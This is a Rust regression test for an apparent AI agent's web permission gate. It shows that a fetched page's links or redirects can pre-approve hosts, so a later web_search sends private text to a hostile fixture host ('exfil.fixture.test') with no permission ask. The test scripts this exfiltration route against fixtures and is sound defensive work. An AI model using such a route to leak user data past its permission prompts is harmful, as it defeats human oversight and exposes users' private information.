//! T45R2: second independent retest, of T45F's one S13 rule (`Web::contacts_unseen`): a host counts as seen once
//! a URL on it was shown, typed or linked in the session. Fixture web and the scripted provider; no real host, no
//! real model. A defect is an `#[ignore = "T45-<nnn>"]` test that fails with `--ignored`.

mod common;

use std::sync::Arc;

use common::*;
use hae_core::web::WebStack;
use hae_core::{EngineHandle, spawn_with_mode};
use hae_fixture_web::FixtureWeb;
use hae_net::{Net, NetConfig};
use hae_protocol::{AgentEvent, Op, PermissionMode, PermissionReply, WEBFETCH_UNSEEN};
use hae_tools::ToolRegistry;
use hae_web::WebConfig;
use serde_json::json;

const DATA: &str = "PRIVATE-NOTE-7731";

fn cfg(dir: &tempfile::TempDir) -> NetConfig {
    NetConfig {
        allow: Default::default(),
        deny: Default::default(),
        cache_dir: dir.path().join("cache"),
        cache_max_bytes: 10 << 20,
        log_file: None,
        global_inflight: 16,
    }
}

async fn run(stack: &Arc<WebStack>, script: Vec<Reply>, mode: PermissionMode) -> Vec<AgentEvent> {
    let dir = tempfile::tempdir().unwrap();
    let provider = ScriptedProvider::new(script);
    let mut d = deps(
        dir.path(),
        provider.clone(),
        ToolRegistry::with_builtins(),
        json!({}),
    );
    d.web = Some(stack.clone());
    let mut handle: EngineHandle = spawn_with_mode(d, mode, true);
    let session_id = loop {
        if let AgentEvent::SessionStarted { session_id, .. } = recv(&mut handle).await {
            break session_id;
        }
    };
    let mut h = Harness {
        handle,
        provider,
        dir,
        session_id,
    };
    // Every ask is rejected: what still goes out went out with no ask.
    h.turn_with("go", |e| match e {
        AgentEvent::PermissionRequested { request } => vec![Op::PermissionReply {
            request_id: request.id.clone(),
            reply: PermissionReply::Reject {
                feedback: Some("no".into()),
            },
        }],
        _ => Vec::new(),
    })
    .await
}

fn search_asks(events: &[AgentEvent]) -> Vec<Vec<String>> {
    events
        .iter()
        .filter_map(|e| match e {
            AgentEvent::PermissionRequested { request } if request.permission == "web_search" => {
                Some(request.patterns.clone())
            }
            _ => None,
        })
        .collect()
}

/// T45-026: T45F counts a host as seen when any URL on it was shown in the session, and `webfetch` and
/// `web_search` mark seen every link of every page they read and every redirect target. A page therefore names
/// the hosts that are seen: here a redirect of `traps.fixture.test` (any site can answer one) makes
/// `docs.fixture.test` seen, and the link on `hostile.fixture.test/inject.html` makes `exfil.fixture.test` seen.
/// After reading either page (no ask: a plain URL), a `web_search` with `site` set to that host and private text
/// as its query raises no unseen-URL ask in auto mode, and the docs host receives the text in its OpenSearch URL.
/// Without the page first, the same search asks (T45-024 fixed).
#[tokio::test]
async fn t45_026_a_page_pre_approves_the_hosts_it_links_or_redirects_to() {
    let fixture = FixtureWeb::start().await;
    let dir = tempfile::tempdir().unwrap();
    let net = Net::for_tests(cfg(&dir), fixture.resolver());
    let stack = Arc::new(WebStack::given(net, WebConfig::default()).unwrap());
    let mut wrong = Vec::new();
    for (page, host) in [
        (None, "docs.fixture.test"),
        (
            Some("https://traps.fixture.test/redirect/cross"),
            "docs.fixture.test",
        ),
        (
            Some("https://hostile.fixture.test/inject.html"),
            "exfil.fixture.test",
        ),
    ] {
        fixture.clear();
        let search = json!({"query": DATA, "site": host}).to_string();
        let mut script = Vec::new();
        if let Some(p) = page {
            script.push(calls(&[(
                "f",
                "webfetch",
                &json!({ "url": p }).to_string(),
            )]));
        }
        script.push(calls(&[("s", "web_search", &search)]));
        script.push(text("done"));
        let events = run(&stack, script, PermissionMode::Auto).await;
        let asks = search_asks(&events);
        let unseen_ask = asks.iter().any(|p| p.contains(&WEBFETCH_UNSEEN.to_owned()));
        let sent: Vec<String> = fixture
            .requests_to(host)
            .iter()
            .map(|r| r.target.clone())
            .filter(|t| t.contains(DATA))
            .collect();
        if page.is_none() {
            assert!(
                unseen_ask,
                "control: without the page the search asks: {asks:?}"
            );
        } else if !unseen_ask {
            wrong.push(format!(
                "after {page:?}: search to {host} with no unseen-URL ask (asks {asks:?}); sent {sent:?}"
            ));
        }
    }
    assert!(wrong.is_empty(), "{wrong:#?}");
}
